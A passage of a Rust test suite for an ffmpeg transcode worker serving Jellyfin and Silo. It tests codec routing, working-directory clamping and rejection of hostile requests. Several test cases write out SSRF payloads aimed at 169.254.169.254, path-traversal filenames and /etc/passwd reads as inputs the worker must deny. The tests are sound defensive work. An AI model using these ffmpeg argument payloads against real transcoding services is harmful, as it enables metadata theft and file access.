    unavail_cfg.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD128"),
        vendor_id: Some("0x1002".to_string()),
    }]);
    unavail_cfg.capabilities_override = Some(TranscodeCapabilities {
        ffmpeg_path: fake_ffmpeg.to_string_lossy().into_owned(),
        encoders: vec!["h264_vaapi".into(), "libx264".into()],
        vulkan_compute: Some(false),
        vulkan_video: Some(false),
        ..Default::default()
    });
    let (uc_shutdown, uc_worker) = start_fixture_worker(unavail_cfg).await;
    let err_unavail =
        run_worker_args(unavail_compute_sock, hdr_tonemap_args.clone(), cwd.clone()).await;
    assert!(matches!(
        err_unavail,
        Err((ErrorKind::DeviceUnavailable, _))
    ));
    let _ = uc_shutdown.send(());
    let _ = uc_worker.await;

    // 2c. Off-mode worker with vulkan_video=true and codec-specific capabilities_override allows
    //     supported Vulkan Video decode/encode codecs and rejects unsupported codecs.
    let vkv_sock = dir.path().join("vkvideo.sock");
    let mut vkv_cfg = WorkerConfig::for_paths(vkv_sock.clone(), fake_ffmpeg.clone());
    vkv_cfg.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD128"),
        vendor_id: Some("0x1002".to_string()),
    }]);
    vkv_cfg.vulkan_video = true;
    vkv_cfg.capabilities_override = Some(TranscodeCapabilities {
        ffmpeg_path: fake_ffmpeg.to_string_lossy().into_owned(),
        encoders: vec!["h264_vulkan".into(), "libx264".into()],
        vulkan_compute: Some(true),
        vulkan_video: Some(true),
        vulkan_video_decode_codecs: vec!["h264".into(), "hevc".into()],
        vulkan_video_encode_codecs: vec!["h264".into()],
        ..Default::default()
    });
    let (vkv_shutdown, vkv_worker) = start_fixture_worker(vkv_cfg).await;

    let ok_vkv = run_worker_args(vkv_sock.clone(), vk_video_args.clone(), cwd.clone())
        .await
        .expect("supported Vulkan Video decode(hevc)+encode(h264) should succeed");
    assert!(ok_vkv.contains(&"h264_vulkan".to_string()));

    let mut unsupported_dec = vk_video_args.clone();
    unsupported_dec[7] = "av1".to_string();
    let err_vkv_dec = run_worker_args(vkv_sock.clone(), unsupported_dec, cwd.clone()).await;
    assert!(matches!(
        err_vkv_dec,
        Err((ErrorKind::DeviceUnavailable, _))
    ));

    let mut unsupported_enc = vk_video_args.clone();
    unsupported_enc[11] = "hevc_vulkan".to_string();
    let err_vkv_enc = run_worker_args(vkv_sock, unsupported_enc, cwd.clone()).await;
    assert!(matches!(
        err_vkv_enc,
        Err((ErrorKind::DeviceUnavailable, _))
    ));
    let _ = vkv_shutdown.send(());
    let _ = vkv_worker.await;

    // 3. Adapt mode All with vulkan_video=false adapts pure Vulkan Video job to CPU (libx264),
    //    while Gpu mode rejects it (fallback encoders must NOT synthesize *_vulkan when disabled).
    let gpu_sock = dir.path().join("gpu.sock");
    let mut gpu_cfg = WorkerConfig::for_paths(gpu_sock.clone(), fake_ffmpeg.clone());
    gpu_cfg.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD128"),
        vendor_id: Some("0x1002".to_string()),
    }]);
    gpu_cfg.adapt_backend_mode = BackendAdaptMode::Gpu;
    let (gpu_shutdown, gpu_worker) = start_fixture_worker(gpu_cfg).await;

    let gpu_vk_err = run_worker_args(gpu_sock, vk_video_args.clone(), cwd.clone()).await;
    assert!(matches!(gpu_vk_err, Err((ErrorKind::DeviceUnavailable, _))));

    let _ = gpu_shutdown.send(());
    let _ = gpu_worker.await;

    let all_sock = dir.path().join("all.sock");
    let mut all_cfg = WorkerConfig::for_paths(all_sock.clone(), fake_ffmpeg.clone());
    all_cfg.render_nodes_override = Some(vec![RenderNode {
        path: PathBuf::from("/dev/dri/renderD128"),
        vendor_id: Some("0x1002".to_string()),
    }]);
    all_cfg.adapt_backend_mode = BackendAdaptMode::All;
    let (all_shutdown, all_worker) = start_fixture_worker(all_cfg).await;

    let cpu_from_vk = run_worker_args(all_sock, vk_video_args.clone(), cwd.clone())
        .await
        .expect("All mode should adapt pure Vulkan Video job to CPU libx264");
    assert!(cpu_from_vk.contains(&"libx264".to_string()));
    assert!(!cpu_from_vk.contains(&"h264_vulkan".to_string()));

    let _ = all_shutdown.send(());
    let _ = all_worker.await;

    // 4. Local shim fallback applies scale_vaapi pre-scale by default, and respects opt-out env vars.
    let shim = symlink_ffmpeg_shim(dir.path());
    let missing_sock = dir.path().join("absent.sock");

    let local_opt = StdCommand::new(&shim)
        .args(&hdr_tonemap_args)
        .env(ENV_REAL_FFMPEG, &fake_ffmpeg)
        .env(ENV_DISPATCHER_SOCKET, &missing_sock)
        .env(ENV_WORKER_OPTIMIZE_VULKAN_TONEMAP, "1")
        .env(ENV_WORKER_VULKAN_COMPUTE, "1")
        .env_remove(ENV_SHIM_RECURSION_GUARD)
        .output()
        .expect("run local shim with HDR tonemap");
    assert!(local_opt.status.success());
    let local_opt_stdout = String::from_utf8_lossy(&local_opt.stdout);
    assert!(
        local_opt_stdout.contains(
            "ARG:scale_vaapi=w=1920:h=1080:format=p010,hwmap=derive_device=vulkan,libplacebo="
        ),
        "expected local shim pre-scale optimization, got: {local_opt_stdout}"
    );

    let local_opt_out = StdCommand::new(&shim)
        .args(&hdr_tonemap_args)
        .env(ENV_REAL_FFMPEG, &fake_ffmpeg)
        .env(ENV_DISPATCHER_SOCKET, &missing_sock)
        .env(ENV_WORKER_OPTIMIZE_VULKAN_TONEMAP, "0")
        .env(ENV_WORKER_VULKAN_COMPUTE, "1")
        .env_remove(ENV_SHIM_RECURSION_GUARD)
        .output()
        .expect("run local shim with tonemap opt disabled");
    assert!(local_opt_out.status.success());
    let local_opt_out_stdout = String::from_utf8_lossy(&local_opt_out.stdout);
    assert!(
        !local_opt_out_stdout.contains("scale_vaapi="),
        "opt-out must skip pre-scale rewrite, got: {local_opt_out_stdout}"
    );
}

#[tokio::test]
async fn worker_clamps_absent_silo_cwd_and_preserves_silo_fmp4_session_cwd() {
    let dir = TempDir::new("silo-cwd-fmp4");
    let safe_dir = dir.path().join("worker-run");
    let silo_cache_root = dir.path().join("var-cache-silo");
    let silo_session_dir = silo_cache_root.join("transcode/session-42");
    fs::create_dir_all(&safe_dir).unwrap();
    fs::set_permissions(&safe_dir, fs::Permissions::from_mode(0o700)).unwrap();
    fs::create_dir_all(&silo_session_dir).unwrap();

    // Fake ffmpeg that prints its cwd and, when invoked with `-hls_segment_type fmp4`,
    // writes relative `init.mp4` into its current working directory (matching Silo's fMP4 HLS).
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "fake-silo-ffmpeg.sh",
        r#"#!/usr/bin/env sh
printf 'PWD=%s\n' "$(pwd)"
for a in "$@"; do
  if [ "$a" = "fmp4" ]; then
    printf 'fmp4-init-box' > init.mp4
  fi
done
exit 0
"#,
    );

    let worker_sock = safe_dir.join("worker.sock");
    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg);
    cfg.safe_cwd = Some(safe_dir.clone());
    cfg.allowed_cwd_roots = Some(vec![silo_cache_root.clone()]);
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    // 1. Absent controller-local cwd (e.g. /var/lib/silo on a worker without Silo) must NOT
    //    hard-fail with InvalidRequest; it clamps to safe_cwd and succeeds.
    {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/movie.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "/var/cache/silo/af-tmp/out.wav".into(),
                ],
                cwd: "/nonexistent-af-silo-var-lib-dir".into(),
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        assert_eq!(read_frame(&mut s).await.unwrap(), Some(Frame::Started));
        let mut stdout = Vec::new();
        loop {
            match read_frame(&mut s).await.unwrap().expect("frame") {
                Frame::Stdout(b) => stdout.extend_from_slice(&b),
                Frame::Exit(code) => {
                    assert_eq!(code, 0);
                    break;
                }
                Frame::Stderr(_) => {}
                other => panic!("unexpected frame: {other:?}"),
            }
        }
        let expected_empty_cwd = fs::canonicalize(safe_dir.join("empty-cwd")).unwrap();
        let expected_pwd = format!("PWD={}\n", expected_empty_cwd.display());
        assert_eq!(String::from_utf8_lossy(&stdout), expected_pwd);
        assert_eq!(
            fs::symlink_metadata(&expected_empty_cwd)
                .unwrap()
                .permissions()
                .mode()
                & 0o7777,
            0o555
        );
    }

    // 2. Silo fMP4 HLS session dir inside allowed_cwd_roots is preserved so relative `init.mp4`
    //    writes land inside the session directory.
    {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/movie.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "-f".into(),
                    "hls".into(),
                    "-hls_segment_type".into(),
                    "fmp4".into(),
                    format!("{}/stream.m3u8", silo_session_dir.display()),
                ],
                cwd: silo_session_dir.to_string_lossy().into_owned(),
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        assert_eq!(read_frame(&mut s).await.unwrap(), Some(Frame::Started));
        let mut stdout = Vec::new();
        loop {
            match read_frame(&mut s).await.unwrap().expect("frame") {
                Frame::Stdout(b) => stdout.extend_from_slice(&b),
                Frame::Exit(code) => {
                    assert_eq!(code, 0);
                    break;
                }
                Frame::Stderr(_) => {}
                other => panic!("unexpected frame: {other:?}"),
            }
        }
        let expected_pwd = format!(
            "PWD={}\n",
            fs::canonicalize(&silo_session_dir).unwrap().display()
        );
        assert_eq!(String::from_utf8_lossy(&stdout), expected_pwd);
        assert_eq!(
            fs::read_to_string(silo_session_dir.join("init.mp4")).unwrap(),
            "fmp4-init-box"
        );
    }

    // 3. S-04 regression: when requested cwd is clamped to safe_dir (/run/aetherflow-transcode-worker),
    //    jobs with cwd-relative outputs (positional worker.sock, relative -hls_segment_filename,
    //    or -report) MUST be rejected with InvalidRequest before spawning ffmpeg.
    for (label, args) in [
        (
            "relative positional worker.sock + relative hls_segment_filename",
            vec![
                "-i".into(),
                "/srv/media/movie.mkv".into(),
                "-c:v".into(),
                "libx264".into(),
                "-f".into(),
                "hls".into(),
                "-hls_flags".into(),
                "temp_file".into(),
                "-hls_segment_filename".into(),
                "seg%d.ts".into(),
                "worker.sock".into(),
            ],
        ),
        (
            "relative -hls_segment_filename with absolute playlist",
            vec![
                "-i".into(),
                "/srv/media/movie.mkv".into(),
                "-c:v".into(),
                "libx264".into(),
                "-f".into(),
                "hls".into(),
                "-hls_segment_filename".into(),
                "seg%d.ts".into(),
                format!("{}/stream.m3u8", silo_session_dir.display()),
            ],
        ),
        (
            "implicit cwd log via -report",
            vec![
                "-report".into(),
                "-i".into(),
                "/srv/media/movie.mkv".into(),
                "-c:v".into(),
                "libx264".into(),
                format!("{}/out.mp4", silo_session_dir.display()),
            ],
        ),
    ] {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args,
                cwd: silo_cache_root
                    .join("transcode/nonexistent-session")
                    .to_string_lossy()
                    .into_owned(),
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        match read_frame(&mut s).await.unwrap().expect("error frame") {
            Frame::Error { kind, message } => {
                assert_eq!(kind, ErrorKind::InvalidRequest, "case: {label}");
                assert!(
                    message.contains("clamped"),
                    "expected clamped cwd error for {label}, got: {message}"
                );
            }
            other => panic!("expected InvalidRequest error for {label}, got: {other:?}"),
        }
    }
    assert!(
        !safe_dir.join("init.mp4").exists(),
        "rejected clamped-cwd job must never execute ffmpeg inside safe_dir"
    );

    // 4. L-02 + S-04 interaction: Jellyfin fMP4 HLS with clamped cwd (e.g. /var/lib/jellyfin),
    //    relative -hls_fmp4_init_filename, and absolute playlist/segments MUST still succeed
    //    because FFmpeg resolves -hls_fmp4_init_filename relative to the playlist directory, not cwd.
    {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(
            &mut s,
            &Frame::Start(StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/movie.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "-f".into(),
                    "hls".into(),
                    "-hls_segment_type".into(),
                    "fmp4".into(),
                    "-hls_fmp4_init_filename".into(),
                    "ea514d-1.mp4".into(),
                    "-hls_segment_filename".into(),
                    format!("{}/ea514d%d.mp4", silo_session_dir.display()),
                    format!("{}/ea514d.m3u8", silo_session_dir.display()),
                ],
                cwd: "/nonexistent-jellyfin-var-lib-dir".into(),
                env_subset: vec![],
            }),
        )
        .await
        .unwrap();
        assert_eq!(read_frame(&mut s).await.unwrap(), Some(Frame::Started));
        loop {
            match read_frame(&mut s).await.unwrap().expect("frame") {
                Frame::Exit(code) => {
                    assert_eq!(code, 0);
                    break;
                }
                Frame::Stdout(_) | Frame::Stderr(_) => {}
                other => panic!("unexpected frame: {other:?}"),
            }
        }
    }

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;
}

#[tokio::test]
async fn worker_enforces_generic_deny_zones_and_stream_specifier_hardening() {
    let dir = TempDir::new("deny-zones");
    let marker = dir.path().join("must-not-spawn");
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "real-ffmpeg",
        &format!(
            "#!/bin/sh\necho SPAWNED > '{}'\necho OK\nexit 0\n",
            marker.display()
        ),
    );
    let worker_sock = dir.path().join("worker.sock");
    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg);
    cfg.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    let rejected_requests: Vec<(&str, StartRequest)> = vec![
        (
            "unknown AVOption targeting /etc",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-future_avoption".into(),
                    "/etc/passwd".into(),
                    "/var/cache/jellyfin/transcodes/out.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "unknown AVOption targeting worker runtime dir",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-future_avoption".into(),
                    "/run/aetherflow-transcode-worker/pwn".into(),
                    "/var/cache/jellyfin/transcodes/out.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "unknown AVOption targeting worker cache dir",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-future_avoption".into(),
                    "/var/cache/aetherflow-transcode-worker/pwn".into(),
                    "/var/cache/jellyfin/transcodes/out.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "cwd inside /etc",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "/var/cache/jellyfin/transcodes/out.mp4".into(),
                ],
                cwd: "/etc".into(),
                env_subset: vec![],
            },
        ),
        (
            "env TMPDIR inside /etc",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "/var/cache/jellyfin/transcodes/out.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![("TMPDIR".into(), "/etc".into())],
            },
        ),
        (
            "rereview-r2 finding 1: -progress:0 SSRF",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-progress:0".into(),
                    "http://169.254.169.254/exfil".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "/var/cache/jellyfin/transcodes/out.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "rereview-r2 finding 1: -filter_complex:0 double-escaped movie SSRF",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-filter_complex:0".into(),
                    r"movie=filename=http\\://169.254.169.254\\:80/ssrf.mp4[v]".into(),
                    "-map".into(),
                    "[v]".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "/var/cache/jellyfin/transcodes/out.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "rereview-r2 finding 1: -report:0 under clamped cwd",
            StartRequest {
                args: vec![
                    "-report:0".into(),
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "/var/cache/jellyfin/transcodes/out.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "rereview-r2 finding 2: -hls_master_name traversal under clamped cwd",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "-f".into(),
                    "dash".into(),
                    "-hls_playlist".into(),
                    "1".into(),
                    "-hls_master_name".into(),
                    "../../silo/pwn.m3u8".into(),
                    "/var/cache/jellyfin/transcodes/manifest.mpd".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
    ];

    for (label, req) in rejected_requests {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(&mut s, &Frame::Start(req)).await.unwrap();
        let reply = read_frame(&mut s).await.unwrap().expect("error frame");
        assert!(
            matches!(
                reply,
                Frame::Error {
                    kind: ErrorKind::InvalidRequest,
                    ..
                }
            ),
            "worker must reject '{label}' with InvalidRequest, got {reply:?}"
        );
    }
    assert!(
        !marker.exists(),
        "real ffmpeg must never spawn for denied requests"
    );

    // Legitimate request with /usr/share/fonts, /var/lib/jellyfin subtitles, and trailing -loglevel error succeeds.
    let mut ok_stream = UnixStream::connect(&worker_sock).await.unwrap();
    write_frame(
        &mut ok_stream,
        &Frame::Start(StartRequest {
            args: vec![
                "-i".into(),
                "/srv/media/x.mkv".into(),
                "-vf".into(),
                "subtitles=f='/var/lib/jellyfin/data/subtitles/sub.ass':fontsdir='/usr/share/fonts'"
                    .into(),
                "-c:v".into(),
                "libx264".into(),
                "/var/cache/jellyfin/transcodes/out.mp4".into(),
                "-loglevel".into(),
                "error".into(),
            ],
            cwd: "/".into(),
            env_subset: vec![("TMPDIR".into(), "/var/cache/jellyfin/af-tmp".into())],
        }),
    )
    .await
    .unwrap();
    assert_eq!(
        read_frame(&mut ok_stream).await.unwrap(),
        Some(Frame::Started)
    );
    loop {
        match read_frame(&mut ok_stream).await.unwrap().expect("frame") {
            Frame::Exit(code) => {
                assert_eq!(code, 0);
                break;
            }
            Frame::Stdout(_) | Frame::Stderr(_) => {}
            other => panic!("unexpected frame: {other:?}"),
        }
    }

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;
}

#[tokio::test]
async fn worker_clamped_empty_cwd_structurally_blocks_relative_writes_and_allows_etc_fonts() {
    let dir = TempDir::new("empty-cwd-write");
    let runtime_dir = dir.path().join("worker-run");
    fs::create_dir_all(&runtime_dir).unwrap();
    fs::set_permissions(&runtime_dir, fs::Permissions::from_mode(0o700)).unwrap();

    // Fake ffmpeg that prints its cwd and attempts to create a cwd-relative file even when
    // argv only contains an absolute output (simulating an unknown/future file-writing flag).
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "attempt-cwd-write.sh",
        r#"#!/usr/bin/env sh
printf 'PWD=%s\n' "$(pwd -P)"
printf 'FC_FILE=%s\n' "${FONTCONFIG_FILE:-}"
printf 'FC_PATH=%s\n' "${FONTCONFIG_PATH:-}"
if [ "${1:-}" = "-i" ] || printf '%s\n' "$@" | grep -q 'write-trigger'; then
  if printf 'pwn' > escaped-relative.txt 2>/dev/null; then
    printf 'WRITE_SUCCEEDED\n'
    exit 0
  else
    printf 'WRITE_DENIED\n'
    exit 42
  fi
fi
exit 0
"#,
    );

    let worker_sock = runtime_dir.join("worker.sock");
    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg);
    cfg.safe_cwd = Some(runtime_dir.clone());
    cfg.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    let empty_cwd = fs::canonicalize(runtime_dir.join("empty-cwd")).unwrap();
    assert_eq!(
        fs::symlink_metadata(&empty_cwd)
            .unwrap()
            .permissions()
            .mode()
            & 0o7777,
        0o555,
        "worker must create empty-cwd with mode 0555"
    );

    // 1. Job with clamped cwd (`/var/lib/jellyfin`) + forwarded FONTCONFIG_FILE/FONTCONFIG_PATH
    //    under `/etc/fonts` is accepted, runs in `<runtime_dir>/empty-cwd`, and cannot create
    //    any cwd-relative file inside it (when running as non-root, like production workers).
    let mut s = UnixStream::connect(&worker_sock).await.unwrap();
    write_frame(
        &mut s,
        &Frame::Start(StartRequest {
            args: vec![
                "-i".into(),
                "/srv/media/write-trigger.mkv".into(),
                "-c:v".into(),
                "libx264".into(),
                "/var/cache/jellyfin/transcodes/out.mp4".into(),
            ],
            cwd: "/var/lib/jellyfin".into(),
            env_subset: vec![
                ("FONTCONFIG_FILE".into(), "/etc/fonts/fonts.conf".into()),
                (
                    "FONTCONFIG_PATH".into(),
                    "/etc/fonts:/var/cache/jellyfin/fonts".into(),
                ),
            ],
        }),
    )
    .await
    .unwrap();
    assert_eq!(read_frame(&mut s).await.unwrap(), Some(Frame::Started));
    let mut stdout = Vec::new();
    let mut exit_code = None;
    while let Some(frame) = read_frame(&mut s).await.unwrap() {
        match frame {
            Frame::Stdout(b) => stdout.extend_from_slice(&b),
            Frame::Stderr(_) => {}
            Frame::Exit(code) => {
                exit_code = Some(code);
                break;
            }
            other => panic!("unexpected frame: {other:?}"),
        }
    }
    let out_text = String::from_utf8_lossy(&stdout);
    assert!(
        out_text.contains(&format!("PWD={}\n", empty_cwd.display())),
        "expected child cwd to be empty-cwd, got:\n{out_text}"
    );
    assert!(
        out_text.contains("FC_FILE=/etc/fonts/fonts.conf\n"),
        "expected FONTCONFIG_FILE forwarded, got:\n{out_text}"
    );
    assert!(
        out_text.contains("FC_PATH=/etc/fonts:/var/cache/jellyfin/fonts\n"),
        "expected FONTCONFIG_PATH forwarded, got:\n{out_text}"
    );
    // Non-root owner (production worker user & normal test user) cannot write into mode 0555 dir.
    let euid = unsafe { libc::geteuid() };
    if euid != 0 {
        assert_eq!(
            exit_code,
            Some(42),
            "cwd-relative write inside clamped 0555 empty-cwd must fail, got:\n{out_text}"
        );
        assert!(out_text.contains("WRITE_DENIED\n"), "got:\n{out_text}");
        assert!(!empty_cwd.join("escaped-relative.txt").exists());
        assert!(!runtime_dir.join("escaped-relative.txt").exists());
        assert!(
            fs::read_dir(&empty_cwd).unwrap().next().is_none(),
            "empty-cwd must remain completely empty"
        );
    }

    // 2. r3 F1/F2/F4/F6 vectors are rejected with InvalidRequest before spawning ffmpeg.
    for (label, req) in [
        (
            "r3 F1: -f fifo -fifo_format tee SSRF",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "-f".into(),
                    "fifo".into(),
                    "-fifo_format".into(),
                    "tee".into(),
                    "/var/cache/jellyfin/transcodes/ok.ts|[f=mpegts]http://169.254.169.254/exfil"
                        .into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "r3 F1: -vf metadata file= escaped http",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "-vf".into(),
                    r"metadata=mode=print:file=http\\://169.254.169.254\\:80/exfil".into(),
                    "/var/cache/jellyfin/transcodes/ok.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "r3 F1: -f lavfi -graph movie= escaped http",
            StartRequest {
                args: vec![
                    "-f".into(),
                    "lavfi".into(),
                    "-graph".into(),
                    r"movie=http\\://169.254.169.254\\:80/a.mp4".into(),
                    "-i".into(),
                    "dummy".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "/var/cache/jellyfin/transcodes/ok.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "r3 F1: tee: protocol SSRF",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "-f".into(),
                    "mpegts".into(),
                    "tee:/var/cache/jellyfin/transcodes/ok.ts|http://169.254.169.254/exfil".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "r3 F2: relative -hls_subtitle_path under clamped cwd",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "-f".into(),
                    "hls".into(),
                    "-hls_subtitle_path".into(),
                    "pwn.m3u8".into(),
                    "/var/cache/jellyfin/transcodes/ok.m3u8".into(),
                ],
                cwd: "/var/lib/jellyfin".into(),
                env_subset: vec![],
            },
        ),
        (
            "r3 F2: relative -x265-params stats= under clamped cwd",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx265".into(),
                    "-x265-params".into(),
                    "pass=1:stats=pwn.log".into(),
                    "/var/cache/jellyfin/transcodes/ok.mp4".into(),
                ],
                cwd: "/var/lib/jellyfin".into(),
                env_subset: vec![],
            },
        ),
        (
            "r3 F4: top-level hidden /home/.ecryptfs",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/home/.ecryptfs/alice/secret".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "/var/cache/jellyfin/transcodes/ok.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![],
            },
        ),
        (
            "r3 F6: FONTCONFIG_FILE=/etc/passwd still denied",
            StartRequest {
                args: vec![
                    "-i".into(),
                    "/srv/media/x.mkv".into(),
                    "-c:v".into(),
                    "libx264".into(),
                    "/var/cache/jellyfin/transcodes/ok.mp4".into(),
                ],
                cwd: "/".into(),
                env_subset: vec![("FONTCONFIG_FILE".into(), "/etc/passwd".into())],
            },
        ),
    ] {
        let mut s = UnixStream::connect(&worker_sock).await.unwrap();
        write_frame(&mut s, &Frame::Start(req)).await.unwrap();
        let reply = read_frame(&mut s).await.unwrap().expect("error frame");
        assert!(
            matches!(
                reply,
                Frame::Error {
                    kind: ErrorKind::InvalidRequest,
                    ..
                }
            ),
            "worker must reject '{label}' with InvalidRequest, got {reply:?}"
        );
    }

    let _ = shutdown_tx.send(());
    let _ = worker_handle.await;
}

#[tokio::test]
async fn worker_emits_worker_unavailable_when_shutting_down_before_start() {
    let dir = TempDir::new("worker-unavail");
    let worker_sock = dir.path().join("worker.sock");
    let marker = dir.path().join("ffmpeg-must-not-run");
    let fake_ffmpeg = write_executable_script(
        dir.path(),
        "ffmpeg-guard",
        &format!("#!/bin/sh\ntouch '{}'\nexit 0\n", marker.display()),
    );

    let mut cfg = WorkerConfig::for_paths(worker_sock.clone(), fake_ffmpeg);
    cfg.safe_cwd = Some(dir.path().to_path_buf());
    cfg.capabilities_override = Some(TranscodeCapabilities::default());
    let (shutdown_tx, worker_handle) = start_fixture_worker(cfg).await;

    // Connect before sending Frame::Start, then trigger worker shutdown while awaiting Start.
    let mut stream = UnixStream::connect(&worker_sock).await.unwrap();
    tokio::time::sleep(Duration::from_millis(25)).await;
    let _ = shutdown_tx.send(());

    let reply = tokio::time::timeout(Duration::from_secs(2), read_frame(&mut stream))
        .await
        .expect("timely WorkerUnavailable reply")
        .expect("valid protocol frame")
        .expect("expected Frame::Error(WorkerUnavailable)");
    assert!(
        matches!(
            reply,
            Frame::Error {
                kind: ErrorKind::WorkerUnavailable,
                ..
            }
        ),
        "draining worker must emit definite pre-spawn ErrorKind::WorkerUnavailable, got: {reply:?}"
    );
    assert!(
        !marker.exists(),
        "draining worker must never spawn ffmpeg before emitting WorkerUnavailable"
    );

    let _ = worker_handle.await;
}
